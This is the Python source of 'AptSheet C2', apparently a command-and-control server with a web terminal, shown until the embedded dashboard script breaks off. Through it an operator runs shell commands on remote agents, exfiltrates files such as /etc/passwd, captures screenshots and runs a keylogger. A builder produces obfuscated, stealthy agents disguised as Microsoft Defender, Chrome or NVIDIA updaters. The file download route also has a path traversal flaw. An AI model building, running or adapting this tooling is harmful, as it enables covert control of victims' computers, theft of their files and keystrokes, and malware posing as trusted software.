#!/usr/bin/env python3
"""
AptSheet C2 - Modern Web UI with Built-in Terminal CLI
Version 2.0 - Complete Revamp

Features:
- Real-time terminal CLI interface (same as shell CLI)
- WebSocket support for live updates
- Dashboard with statistics
- Agent management
- Task monitoring
- File browser
"""
from pathlib import Path
import sys
import json
import time
import threading
import subprocess
import uuid

# Add project root to path (kept as Path for use in build API)
project_root = Path(__file__).parent.parent
if str(project_root) not in sys.path:
    sys.path.insert(0, str(project_root))

try:
    from flask import Flask, render_template, jsonify, request, send_file
    from flask_socketio import SocketIO, emit
    FLASK_AVAILABLE = True
except ImportError:
    FLASK_AVAILABLE = False
    print("[!] Flask not installed: pip install Flask flask-socketio")
    sys.exit(1)

from server.database import C2Database
from server.cli_server import CLIServer
from common.config import MASTER_SHEET_ID, C2_CREDENTIALS
from common.sheet_manager import MasterSheetManager

# Initialize Flask app
app = Flask(__name__,
            template_folder='templates',
            static_folder='static')
app.config['SECRET_KEY'] = 'aptsheet-web-cli-v2-change-in-prod'

# Initialize SocketIO for real-time communication
socketio = SocketIO(app, cors_allowed_origins="*")

# Initialize database and CLI server (shared with main C2)
db = C2Database()
master_manager = MasterSheetManager(C2_CREDENTIALS, MASTER_SHEET_ID)
cli_server = CLIServer(db, master_manager)


# ==========================
# Web Terminal CLI API
# ==========================

class WebCLIClient:
    """Client to communicate with CLI server for web terminal"""

    def __init__(self, cli_server):
        self.cli_server = cli_server

    def send_command(self, command: str, params: dict = None) -> dict:
        """Send command directly to CLI server"""
        return self.cli_server._dispatch_command(command, params or {})


web_cli_client = WebCLIClient(cli_server)

# Store terminal sessions (session_id -> state)
terminal_sessions = {}

# In-memory build job tracking: build_id -> {status, log, output_file}
_build_jobs = {}


@socketio.on('connect')
def handle_connect():
    """Handle new WebSocket connection"""
    session_id = request.sid
    terminal_sessions[session_id] = {
        'current_agent': None,
        'history': []
    }
    emit('connected', {'session_id': session_id})


@socketio.on('disconnect')
def handle_disconnect():
    """Handle WebSocket disconnection"""
    session_id = request.sid
    if session_id in terminal_sessions:
        del terminal_sessions[session_id]


@socketio.on('terminal_command')
def handle_terminal_command(data):
    """
    Handle terminal command from web UI
    Mimics the exact behavior of the shell CLI
    """
    session_id = request.sid
    command_line = data.get('command', '').strip()

    if not command_line:
        return

    # Get session state
    session = terminal_sessions.get(session_id, {})
    current_agent = session.get('current_agent')

    # Parse command
    parts = command_line.split()
    command = parts[0].lower()
    args = parts[1:] if len(parts) > 1 else []

    try:
        # Handle commands
        if command == 'help':
            emit('terminal_output', {
                'type': 'help',
                'content': get_help_text()
            })

        elif command == 'clear':
            emit('terminal_output', {'type': 'clear'})

        elif command in ['exit', 'quit']:
            emit('terminal_output', {
                'type': 'info',
                'content': 'Use the close button to exit the terminal'
            })

        elif command == 'agents':
            response = web_cli_client.send_command('list_agents')
            if response.get('success'):
                emit('terminal_output', {
                    'type': 'agents',
                    'content': response['agents']
                })
            else:
                emit('terminal_output', {
                    'type': 'error',
                    'content': response.get('error', 'Failed to list agents')
                })

        elif command == 'use':
            if not args:
                emit('terminal_output', {
                    'type': 'error',
                    'content': 'Usage: use <agent_id>'
                })
                return

            agent_id = args[0]
            response = web_cli_client.send_command('get_agent', {'agent_id': agent_id})

            if response.get('success'):
                agent = response['agent']
                session['current_agent'] = agent
                terminal_sessions[session_id] = session

                emit('terminal_output', {
                    'type': 'agent_selected',
                    'content': agent
                })
            else:
                emit('terminal_output', {
                    'type': 'error',
                    'content': response.get('error', 'Agent not found')
                })

        elif command == 'back':
            session['current_agent'] = None
            terminal_sessions[session_id] = session
            emit('terminal_output', {
                'type': 'info',
                'content': 'Deselected agent'
            })

        elif command == 'info':
            if not current_agent:
                emit('terminal_output', {
                    'type': 'error',
                    'content': 'No agent selected. Use: use <agent_id>'
                })
                return

            # Get tasks for this agent
            response = web_cli_client.send_command('get_agent_tasks', {
                'agent_id': current_agent['agent_id']
            })

            emit('terminal_output', {
                'type': 'agent_info',
                'content': {
                    'agent': current_agent,
                    'tasks': response.get('tasks', []) if response.get('success') else []
                }
            })

        elif command == 'stats':
            response = web_cli_client.send_command('get_stats')
            if response.get('success'):
                emit('terminal_output', {
                    'type': 'stats',
                    'content': response['stats']
                })
            else:
                emit('terminal_output', {
                    'type': 'error',
                    'content': 'Failed to get stats'
                })

        # Agent commands (require active agent)
        elif command in ['shell', 'download', 'sysinfo', 'screenshot',
                        'keylog_start', 'keylog_stop', 'keylog_dump', 'ls', 'pwd']:
            if not current_agent:
                emit('terminal_output', {
                    'type': 'error',
                    'content': 'No agent selected. Use: use <agent_id>'
                })
                return

            # Create task
            task_args = ' '.join(args) if args else ''
            response = web_cli_client.send_command('create_task', {
                'agent_id': current_agent['agent_id'],
                'command': command,
                'args': task_args
            })

            if response.get('success'):
                task_id = response['task_id']
                emit('terminal_output', {
                    'type': 'task_created',
                    'content': {
                        'task_id': task_id,
                        'command': command,
                        'args': task_args
                    }
                })

                # Start polling for result (send task_id to client for monitoring)
                emit('task_monitor_start', {'task_id': task_id})
            else:
                emit('terminal_output', {
                    'type': 'error',
                    'content': response.get('error', 'Failed to create task')
                })

        else:
            emit('terminal_output', {
                'type': 'error',
                'content': f'Unknown command: {command}. Type "help" for available commands.'
            })

    except Exception as e:
        emit('terminal_output', {
            'type': 'error',
            'content': f'Error: {str(e)}'
        })


@socketio.on('task_status_poll')
def handle_task_status_poll(data):
    """Poll for task status and result"""
    task_id = data.get('task_id')
    session_id = request.sid
    session = terminal_sessions.get(session_id, {})
    current_agent = session.get('current_agent')

    if not task_id or not current_agent:
        return

    # Check task status
    response = web_cli_client.send_command('get_task_status', {'task_id': task_id})

    if not response.get('success'):
        return

    task = response['task']
    status = task.get('status')

    if status == 'completed':
        result_session_id = task.get('result', '')

        if result_session_id and result_session_id != 'success':
            # Get result
            result_response = web_cli_client.send_command('get_task_result', {
                'agent_id': current_agent['agent_id'],
                'session_id': result_session_id
            })

            if result_response.get('success'):
                emit('task_result', {
                    'task_id': task_id,
                    'status': 'completed',
                    'result': result_response['result']
                })
            else:
                emit('task_result', {
                    'task_id': task_id,
                    'status': 'completed',
                    'result': 'Task completed but result not available yet'
                })
        else:
            emit('task_result', {
                'task_id': task_id,
                'status': 'completed',
                'result': 'Task completed successfully'
            })

    elif status == 'failed':
        emit('task_result', {
            'task_id': task_id,
            'status': 'failed',
            'result': task.get('result', 'Task failed')
        })


def get_help_text():
    """Return help text for terminal"""
    return """
<span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span>
<span style="color: #00ffff; font-weight: bold;">  APTSHEET C2 - WEB TERMINAL HELP</span>
<span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span>

<span style="color: #ffaa00; font-weight: bold;">General Commands:</span>
  <span style="color: #00ff00;">agents</span>              List all registered agents
  <span style="color: #00ff00;">use</span> &lt;agent_id&gt;     Select an agent for interaction
  <span style="color: #00ff00;">back</span>                Deselect current agent
  <span style="color: #00ff00;">info</span>                Show detailed info about current agent
  <span style="color: #00ff00;">stats</span>               Show server statistics
  <span style="color: #00ff00;">clear</span>               Clear terminal screen
  <span style="color: #00ff00;">help</span>                Show this help message

<span style="color: #ffaa00; font-weight: bold;">Agent Commands</span> (require agent selection with 'use'):
  <span style="color: #00ff00;">shell</span> &lt;command&gt;    Execute shell command on agent
  <span style="color: #00ff00;">download</span> &lt;path&gt;    Exfiltrate file from agent
  <span style="color: #00ff00;">sysinfo</span>             Get system information
  <span style="color: #00ff00;">screenshot</span>          Capture screenshot
  <span style="color: #00ff00;">ls</span> &lt;path&gt;          List directory contents
  <span style="color: #00ff00;">pwd</span>                 Get current working directory
  <span style="color: #00ff00;">keylog_start</span>        Start keylogger
  <span style="color: #00ff00;">keylog_stop</span>         Stop keylogger
  <span style="color: #00ff00;">keylog_dump</span>         Dump captured keystrokes

<span style="color: #ffaa00; font-weight: bold;">Examples:</span>
  <span style="color: #888;">aptsheet&gt;</span> agents
  <span style="color: #888;">aptsheet&gt;</span> use 74969f87
  <span style="color: #888;">aptsheet (srv-oteria)&gt;</span> shell whoami
  <span style="color: #888;">aptsheet (srv-oteria)&gt;</span> ls /tmp
  <span style="color: #888;">aptsheet (srv-oteria)&gt;</span> download /etc/passwd

<span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span>
"""


# ==========================
# REST API Endpoints
# ==========================

@app.route('/')
def index():
    """Main dashboard with integrated terminal"""
    return render_template('dashboard.html')


@app.route('/api/agents')
def api_agents():
    """Get all agents from database"""
    try:
        agents = db.get_all_agents()
        return jsonify({
            'success': True,
            'agents': agents,
            'count': len(agents)
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/agent/<agent_id>')
def api_agent_detail(agent_id):
    """Get agent details"""
    try:
        agent = db.get_agent(agent_id)
        if not agent:
            return jsonify({
                'success': False,
                'error': 'Agent not found'
            }), 404

        tasks = db.get_agent_tasks(agent_id)

        return jsonify({
            'success': True,
            'agent': agent,
            'tasks': tasks
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/stats')
def api_stats():
    """Get server statistics"""
    try:
        stats = db.get_stats()
        agents = db.get_all_agents()

        # Calculate additional stats
        active_agents = sum(1 for a in agents if a.get('status') == 'active')

        return jsonify({
            'success': True,
            'stats': {
                **stats,
                'active_agents': active_agents,
                'total_agents': len(agents)
            }
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/tasks')
def api_tasks():
    """Get all tasks"""
    try:
        # Get recent tasks (last 100)
        import sqlite3
        with sqlite3.connect(db.db_path) as conn:
            conn.row_factory = sqlite3.Row
            cursor = conn.cursor()
            cursor.execute("""
                SELECT * FROM tasks
                ORDER BY created DESC
                LIMIT 100
            """)
            tasks = [dict(row) for row in cursor.fetchall()]

        return jsonify({
            'success': True,
            'tasks': tasks
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/files')
def api_files():
    """Get reconstructed files"""
    try:
        from common.config import RECONSTRUCTED_DIR
        import os

        files = []
        if os.path.exists(RECONSTRUCTED_DIR):
            for filename in os.listdir(RECONSTRUCTED_DIR):
                filepath = os.path.join(RECONSTRUCTED_DIR, filename)
                if os.path.isfile(filepath):
                    size = os.path.getsize(filepath)
                    files.append({
                        'filename': filename,
                        'size': size,
                        'size_human': format_bytes(size),
                        'modified': os.path.getmtime(filepath)
                    })

        files.sort(key=lambda x: x['modified'], reverse=True)

        return jsonify({
            'success': True,
            'files': files
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/files/<filename>')
def api_download_file(filename):
    """Download file"""
    try:
        from common.config import RECONSTRUCTED_DIR
        import os

        filepath = os.path.join(RECONSTRUCTED_DIR, filename)
        if not os.path.exists(filepath):
            return jsonify({
                'success': False,
                'error': 'File not found'
            }), 404

        return send_file(filepath, as_attachment=True)
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/build', methods=['POST'])
def api_build():
    """Start an agent build job (runs in background thread)"""
    try:
        data = request.get_json() or {}

        master_sheet = data.get('master_sheet', MASTER_SHEET_ID)
        if not master_sheet:
            return jsonify({'success': False, 'error': 'master_sheet required'}), 400

        name = data.get('name', 'agent')
        platform = data.get('platform', 'current')
        obfuscation = str(data.get('obfuscation', 2))
        stealth = bool(data.get('stealth', False))
        metadata_template = data.get('metadata_template', 'microsoft_update')

        build_id = str(uuid.uuid4())[:8]
        _build_jobs[build_id] = {
            'status': 'running',
            'log': [],
            'output_file': None,
        }

        def _run_build():
            build_script = str(project_root / 'builder' / 'build_cli.py')
            cmd = [
                'python3', build_script, 'build',
                '--master-sheet', master_sheet,
                '--name', name,
                '--platform', platform,
                '--obfuscation', obfuscation,
                '--metadata-template', metadata_template,
            ]
            if stealth:
                cmd.append('--stealth')

            try:
                proc = subprocess.Popen(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    cwd=str(project_root),
                )
                for line in proc.stdout:
                    _build_jobs[build_id]['log'].append(line.rstrip())
                proc.wait()

                if proc.returncode == 0:
                    _build_jobs[build_id]['status'] = 'completed'
                    # Find the output binary
                    dist_dir = project_root / 'build_output' / 'dist'
                    if dist_dir.exists():
                        candidates = sorted(dist_dir.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True)
                        bins = [p for p in candidates if p.is_file() and not p.suffix == '.json']
                        if bins:
                            _build_jobs[build_id]['output_file'] = bins[0].name
                else:
                    _build_jobs[build_id]['status'] = 'failed'
            except Exception as e:
                _build_jobs[build_id]['log'].append(f'[!] Build error: {e}')
                _build_jobs[build_id]['status'] = 'failed'

        threading.Thread(target=_run_build, daemon=True).start()

        return jsonify({'success': True, 'build_id': build_id})

    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500


@app.route('/api/build/status/<build_id>')
def api_build_status(build_id):
    """Poll build job status and log"""
    job = _build_jobs.get(build_id)
    if not job:
        return jsonify({'success': False, 'error': 'Build job not found'}), 404
    return jsonify({'success': True, **job})


@app.route('/api/build/download/<filename>')
def api_build_download(filename):
    """Download a built agent binary"""
    try:
        filepath = project_root / 'build_output' / 'dist' / filename
        if not filepath.exists():
            return jsonify({'success': False, 'error': 'File not found'}), 404
        return send_file(str(filepath), as_attachment=True)
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500


def format_bytes(size):
    """Format bytes to human readable"""
    for unit in ['B', 'KB', 'MB', 'GB']:
        if size < 1024.0:
            return f"{size:.2f} {unit}"
        size /= 1024.0
    return f"{size:.2f} TB"


def create_templates():
    """Create web UI templates"""
    templates_dir = Path(__file__).parent / 'templates'
    templates_dir.mkdir(exist_ok=True)

    # Only write if doesn't exist (to preserve customizations)
    dashboard_file = templates_dir / 'dashboard.html'
    if not dashboard_file.exists():
        with open(dashboard_file, 'w') as f:
            f.write(get_dashboard_html())
        print(f"[+] Created: {dashboard_file}")


def get_dashboard_html():
    """Return the complete dashboard HTML"""
    return '''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AptSheet C2 - Web Terminal</title>
    <script src="https://cdn.socket.io/4.5.4/socket.io.min.js"></script>
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;700&family=Inter:wght@400;600;700&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }

        body {
            font-family: 'Inter', sans-serif;
            background: #0a0a0a;
            color: #e0e0e0;
            overflow: hidden;
            height: 100vh;
        }

        /* Layout */
        .app-container {
            display: grid;
            grid-template-columns: 300px 1fr;
            grid-template-rows: 60px 1fr;
            height: 100vh;
        }

        /* Header */
        .header {
            grid-column: 1 / -1;
            background: linear-gradient(135deg, #1a1a1a 0%, #2d2d2d 100%);
            border-bottom: 2px solid #00ff00;
            padding: 0 20px;
            display: flex;
            align-items: center;
            justify-content: space-between;
        }

        .header h1 {
            color: #00ff00;
            font-size: 24px;
            font-weight: 700;
            display: flex;
            align-items: center;
            gap: 10px;
        }

        .header-stats {
            display: flex;
            gap: 30px;
            font-size: 14px;
        }

        .stat-item {
            display: flex;
            flex-direction: column;
            align-items: center;
        }

        .stat-label {
            color: #888;
            font-size: 11px;
            text-transform: uppercase;
        }

        .stat-value {
            color: #00ff00;
            font-size: 18px;
            font-weight: 700;
        }

        /* Sidebar */
        .sidebar {
            background: #1a1a1a;
            border-right: 1px solid #333;
            display: flex;
            flex-direction: column;
        }

        .sidebar-section {
            padding: 15px;
            border-bottom: 1px solid #333;
        }

        .sidebar-section h3 {
            color: #00ff00;
            font-size: 12px;
            text-transform: uppercase;
            margin-bottom: 10px;
            font-weight: 600;
        }

        .agent-list {
            max-height: 300px;
            overflow-y: auto;
        }

        .agent-item {
            padding: 10px;
            background: #2d2d2d;
            border-radius: 4px;
            margin-bottom: 8px;
            cursor: pointer;
            transition: all 0.2s;
            border-left: 3px solid transparent;
        }

        .agent-item:hover {
            background: #3d3d3d;
            border-left-color: #00ff00;
        }

        .agent-item.active {
            background: #3d3d3d;
            border-left-color: #00ff00;
        }

        .agent-id {
            color: #00ff00;
            font-family: 'JetBrains Mono', monospace;
            font-size: 11px;
        }

        .agent-hostname {
            color: #fff;
            font-size: 13px;
            font-weight: 600;
            margin-top: 4px;
        }

        .agent-os {
            color: #888;
            font-size: 11px;
        }

        .agent-status {
            display: inline-block;
            width: 8px;
            height: 8px;
            border-radius: 50%;
            margin-right: 5px;
        }

        .agent-status.active { background: #00ff00; }
        .agent-status.registered { background: #ffaa00; }
        .agent-status.offline { background: #ff4444; }

        /* Main Terminal */
        .terminal-container {
            display: flex;
            flex-direction: column;
            background: #0a0a0a;
        }

        .terminal-tabs {
            background: #1a1a1a;
            display: flex;
            padding: 0 10px;
            gap: 5px;
        }

        .terminal-tab {
            padding: 10px 20px;
            background: #0a0a0a;
            border: none;
            color: #888;
            cursor: pointer;
            border-top: 2px solid transparent;
            transition: all 0.2s;
        }

        .terminal-tab.active {
            color: #00ff00;
            border-top-color: #00ff00;
        }

        .terminal-tab:hover {
            color: #00ff00;
        }

        .tab-content {
            flex: 1;
            overflow: hidden;
            display: none;
        }

        .tab-content.active {
            display: flex;
            flex-direction: column;
        }

        /* Terminal */
        .terminal {
            flex: 1;
            background: #0a0a0a;
            font-family: 'JetBrains Mono', monospace;
            font-size: 14px;
            padding: 20px;
            overflow-y: auto;
            display: flex;
            flex-direction: column;
        }

        .terminal-output {
            flex: 1;
            overflow-y: auto;
            margin-bottom: 10px;
        }

        .terminal-line {
            margin-bottom: 5px;
            line-height: 1.6;
        }

        .terminal-prompt {
            color: #00ff00;
            font-weight: 700;
        }

        .terminal-command {
            color: #fff;
        }

        .terminal-result {
            color: #e0e0e0;
            white-space: pre-wrap;
            margin-left: 20px;
        }

        .terminal-error {
            color: #ff4444;
        }

        .terminal-success {
            color: #00ff00;
        }

        .terminal-warning {
            color: #ffaa00;
        }

        .terminal-input-line {
            display: flex;
            align-items: center;
            gap: 10px;
        }

        #terminalInput {
            flex: 1;
            background: transparent;
            border: none;
            color: #fff;
            font-family: 'JetBrains Mono', monospace;
            font-size: 14px;
            outline: none;
        }

        .terminal-cursor {
            display: inline-block;
            width: 8px;
            height: 16px;
            background: #00ff00;
            animation: blink 1s infinite;
        }

        @keyframes blink {
            0%, 50% { opacity: 1; }
            51%, 100% { opacity: 0; }
        }

        /* Task Monitor */
        .task-monitor {
            background: #1a1a1a;
            border-top: 1px solid #333;
            padding: 10px 20px;
            max-height: 120px;
            overflow-y: auto;
        }

        .task-item {
            display: flex;
            justify-content: space-between;
            padding: 5px 0;
            font-size: 12px;
            font-family: 'JetBrains Mono', monospace;
        }

        .task-item.pending { color: #ffaa00; }
        .task-item.completed { color: #00ff00; }
        .task-item.failed { color: #ff4444; }

        /* Dashboard View */
        .dashboard-view {
            padding: 20px;
            overflow-y: auto;
        }

        .stats-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 20px;
            margin-bottom: 30px;
        }

        .stat-card {
            background: #1a1a1a;
            padding: 20px;
            border-radius: 8px;
            border-left: 4px solid #00ff00;
        }

        .stat-card h4 {
            color: #888;
            font-size: 12px;
            text-transform: uppercase;
            margin-bottom: 10px;
        }

        .stat-card .value {
            color: #00ff00;
            font-size: 32px;
            font-weight: 700;
        }

        .data-table {
            background: #1a1a1a;
            border-radius: 8px;
            overflow: hidden;
        }

        .data-table h3 {
            color: #00ff00;
            padding: 15px 20px;
            background: #0a0a0a;
            border-bottom: 1px solid #333;
        }

        table {
            width: 100%;
            border-collapse: collapse;
        }

        table th {
            background: #0a0a0a;
            color: #00ff00;
            padding: 12px 20px;
            text-align: left;
            font-size: 12px;
            text-transform: uppercase;
        }

        table td {
            padding: 12px 20px;
            border-bottom: 1px solid #2d2d2d;
            font-size: 13px;
        }

        table tr:hover {
            background: #2d2d2d;
        }

        .btn {
            background: #00ff00;
            color: #000;
            border: none;
            padding: 6px 12px;
            border-radius: 4px;
            cursor: pointer;
            font-weight: 600;
            font-size: 12px;
            transition: all 0.2s;
        }

        .btn:hover {
            background: #00cc00;
        }

        .btn-secondary {
            background: #555;
            color: #fff;
        }

        .btn-secondary:hover {
            background: #666;
        }

        /* Scrollbar */
        ::-webkit-scrollbar {
            width: 8px;
            height: 8px;
        }

        ::-webkit-scrollbar-track {
            background: #1a1a1a;
        }

        ::-webkit-scrollbar-thumb {
            background: #555;
            border-radius: 4px;
        }

        ::-webkit-scrollbar-thumb:hover {
            background: #666;
        }
    </style>
</head>
<body>
    <div class="app-container">
        <!-- Header -->
        <div class="header">
            <h1>
                <span>🎯</span>
                <span>APTSHEET C2</span>
            </h1>
            <div class="header-stats">
                <div class="stat-item">
                    <div class="stat-label">Agents</div>
                    <div class="stat-value" id="headerAgentCount">0</div>
                </div>
                <div class="stat-item">
                    <div class="stat-label">Tasks</div>
                    <div class="stat-value" id="headerTaskCount">0</div>
                </div>
                <div class="stat-item">
                    <div class="stat-label">API Calls</div>
                    <div class="stat-value" id="headerApiCount">0</div>
                </div>
            </div>
        </div>

        <!-- Sidebar -->
        <div class="sidebar">
            <div class="sidebar-section">
                <h3>🛰️ Active Agents</h3>
                <div class="agent-list" id="agentList">
                    <div style="color: #888; font-size: 12px; text-align: center; padding: 20px;">
                        Loading agents...
                    </div>
                </div>
            </div>
        </div>

        <!-- Main Content -->
        <div class="terminal-container">
            <div class="terminal-tabs">
                <button class="terminal-tab active" onclick="switchTab('terminal', event)">🖥️ Terminal</button>
                <button class="terminal-tab" onclick="switchTab('dashboard', event)">📊 Dashboard</button>
                <button class="terminal-tab" onclick="switchTab('tasks', event)">📋 Tasks</button>
                <button class="terminal-tab" onclick="switchTab('files', event)">📁 Files</button>
                <button class="terminal-tab" onclick="switchTab('builder', event)">🔨 Builder</button>
            </div>

            <!-- Terminal Tab -->
            <div class="tab-content active" id="terminal-tab">
                <div class="terminal">
                    <div class="terminal-output" id="terminalOutput">
                        <div class="terminal-line">
                            <span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span>
                        </div>
                        <div class="terminal-line">
                            <span style="color: #00ffff; font-weight: bold;">  APTSHEET C2 - WEB TERMINAL v2.0</span>
                        </div>
                        <div class="terminal-line">
                            <span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span>
                        </div>
                        <div class="terminal-line" style="margin-top: 10px;">
                            <span style="color: #888;">Type <span style="color: #00ff00;">help</span> for available commands</span>
                        </div>
                        <div class="terminal-line" style="margin-bottom: 20px;">
                            <span style="color: #888;">Type <span style="color: #00ff00;">agents</span> to list all registered agents</span>
                        </div>
                    </div>
                    <div class="terminal-input-line">
                        <span class="terminal-prompt" id="terminalPrompt">aptsheet &gt;</span>
                        <input type="text" id="terminalInput" autofocus autocomplete="off" />
                    </div>
                </div>
                <div class="task-monitor" id="taskMonitor" style="display: none;">
                    <div style="color: #888; font-size: 11px; margin-bottom: 5px;">⏳ Active Tasks:</div>
                    <div id="taskMonitorContent"></div>
                </div>
            </div>

            <!-- Dashboard Tab -->
            <div class="tab-content" id="dashboard-tab">
                <div class="dashboard-view">
                    <div class="stats-grid">
                        <div class="stat-card">
                            <h4>Total Agents</h4>
                            <div class="value" id="statTotalAgents">0</div>
                        </div>
                        <div class="stat-card">
                            <h4>Active Agents</h4>
                            <div class="value" id="statActiveAgents">0</div>
                        </div>
                        <div class="stat-card">
                            <h4>Total Tasks</h4>
                            <div class="value" id="statTotalTasks">0</div>
                        </div>
                        <div class="stat-card">
                            <h4>API Calls Today</h4>
                            <div class="value" id="statApiCalls">0</div>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Tasks Tab -->
            <div class="tab-content" id="tasks-tab">
                <div class="dashboard-view">
                    <div class="data-table">
                        <h3>Recent Tasks</h3>
                        <table>
                            <thead>
                                <tr>
                                    <th>Task ID</th>
                                    <th>Agent</th>
                                    <th>Command</th>
                                    <th>Status</th>
                                    <th>Created</th>
                                </tr>
                            </thead>
                            <tbody id="tasksTableBody">
                                <tr><td colspan="5" style="text-align: center; color: #888;">Loading...</td></tr>
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>

            <!-- Files Tab -->
            <div class="tab-content" id="files-tab">
                <div class="dashboard-view">
                    <div class="data-table">
                        <h3>Exfiltrated Files</h3>
                        <table>
                            <thead>
                                <tr>
                                    <th>Filename</th>
                                    <th>Size</th>
                                    <th>Modified</th>
                                    <th>Actions</th>
                                </tr>
                            </thead>
                            <tbody id="filesTableBody">
                                <tr><td colspan="4" style="text-align: center; color: #888;">Loading...</td></tr>
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>

            <!-- Builder Tab -->
            <div class="tab-content" id="builder-tab">
                <div class="dashboard-view">
                    <div class="data-table" style="margin-bottom: 20px;">
                        <h3>🔨 Agent Builder</h3>
                        <div style="padding: 20px;">
                            <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 15px; margin-bottom: 20px;">
                                <div>
                                    <label style="color: #888; font-size: 12px; text-transform: uppercase; display: block; margin-bottom: 5px;">Master Sheet ID *</label>
                                    <input type="text" id="buildMasterSheet" placeholder="1hI8dd_Mkn0d90uzi0cP_ih3D7IbrbK5P8cDNoxKfZ4U"
                                        style="width: 100%; background: #0a0a0a; border: 1px solid #555; color: #fff; padding: 8px 10px; border-radius: 4px; font-family: monospace; font-size: 12px;" />
                                </div>
                                <div>
                                    <label style="color: #888; font-size: 12px; text-transform: uppercase; display: block; margin-bottom: 5px;">Agent Name</label>
                                    <input type="text" id="buildName" value="agent"
                                        style="width: 100%; background: #0a0a0a; border: 1px solid #555; color: #fff; padding: 8px 10px; border-radius: 4px; font-family: monospace; font-size: 12px;" />
                                </div>
                                <div>
                                    <label style="color: #888; font-size: 12px; text-transform: uppercase; display: block; margin-bottom: 5px;">Target Platform</label>
                                    <select id="buildPlatform" style="width: 100%; background: #0a0a0a; border: 1px solid #555; color: #fff; padding: 8px 10px; border-radius: 4px;">
                                        <option value="current" selected>Current platform (this server)</option>
                                        <option value="windows">Windows .exe (via Wine — Linux only)</option>
                                    </select>
                                </div>
                                <div>
                                    <label style="color: #888; font-size: 12px; text-transform: uppercase; display: block; margin-bottom: 5px;">Obfuscation Level</label>
                                    <select id="buildObfuscation" style="width: 100%; background: #0a0a0a; border: 1px solid #555; color: #fff; padding: 8px 10px; border-radius: 4px;">
                                        <option value="1">1 — Basic (junk code)</option>
                                        <option value="2" selected>2 — Medium (+ decoy imports)</option>
                                        <option value="3">3 — Maximum (+ string encoding)</option>
                                    </select>
                                </div>
                                <div>
                                    <label style="color: #888; font-size: 12px; text-transform: uppercase; display: block; margin-bottom: 5px;">Windows Metadata Template</label>
                                    <select id="buildMetadata" style="width: 100%; background: #0a0a0a; border: 1px solid #555; color: #fff; padding: 8px 10px; border-radius: 4px;">
                                        <option value="microsoft_update" selected>Microsoft Update Service</option>
                                        <option value="microsoft_defender">Microsoft Defender</option>
                                        <option value="adobe_updater">Adobe Updater</option>
                                        <option value="chrome_updater">Chrome Updater</option>
                                        <option value="nvidia_driver">NVIDIA Driver</option>
                                        <option value="generic_system">Generic System</option>
                                        <option value="none">None (no spoofing)</option>
                                    </select>
                                </div>
                            </div>
                            <div style="margin-bottom: 20px;">
                                <label style="display: flex; align-items: center; gap: 10px; color: #e0e0e0; cursor: pointer;">
                                    <input type="checkbox" id="buildStealth" style="width: 16px; height: 16px; accent-color: #00ff00;" />
                                    <span>Stealth mode (no console window on Windows, max obfuscation)</span>
                                </label>
                            </div>
                            <div style="display: flex; gap: 10px; align-items: center;">
                                <button class="btn" onclick="startBuild()" id="buildBtn">🔨 Build Agent</button>
                                <span style="color: #888; font-size: 12px;">Builds for current platform only — run on Windows/Linux/macOS separately for each target</span>
                            </div>
                        </div>
                    </div>

                    <div class="data-table" id="buildOutputCard" style="display: none;">
                        <h3>Build Output</h3>
                        <div style="padding: 20px;">
                            <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 15px;">
                                <span id="buildStatusBadge" style="padding: 4px 10px; border-radius: 4px; font-size: 12px; font-weight: 600;">Running</span>
                                <span id="buildJobId" style="color: #888; font-size: 12px; font-family: monospace;"></span>
                                <span id="buildOutputFile" style="margin-left: auto;"></span>
                            </div>
                            <pre id="buildLog" style="background: #0a0a0a; padding: 15px; border-radius: 4px; font-family: monospace; font-size: 12px; color: #e0e0e0; max-height: 400px; overflow-y: auto; white-space: pre-wrap;"></pre>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script>
        // WebSocket connection
        const socket = io();

        // State
        let currentAgent = null;
        let activeTasks = {};
        let commandHistory = [];
        let historyIndex = -1;

        // Connect
        socket.on('connect', () => {
            console.log('Connected to server');
            addTerminalLine('System', 'Connected to C2 server', 'success');
        });

        socket.on('disconnect', () => {
            console.log('Disconnected from server');
            addTerminalLine('System', 'Disconnected from server', 'warning');
        });

        // Terminal input handling
        const terminalInput = document.getElementById('terminalInput');
        terminalInput.addEventListener('keydown', (e) => {
            if (e.key === 'Enter') {
                const command = terminalInput.value.trim();
                if (command) {
                    handleCommand(command);
                    commandHistory.push(command);
                    historyIndex = commandHistory.length;
                    terminalInput.value = '';
                }
            } else if (e.key === 'ArrowUp') {
                e.preventDefault();
                if (historyIndex > 0) {
                    historyIndex--;
                    terminalInput.value = commandHistory[historyIndex];
                }
            } else if (e.key === 'ArrowDown') {
                e.preventDefault();
                if (historyIndex < commandHistory.length - 1) {
                    historyIndex++;
                    terminalInput.value = commandHistory[historyIndex];
                } else {
                    historyIndex = commandHistory.length;
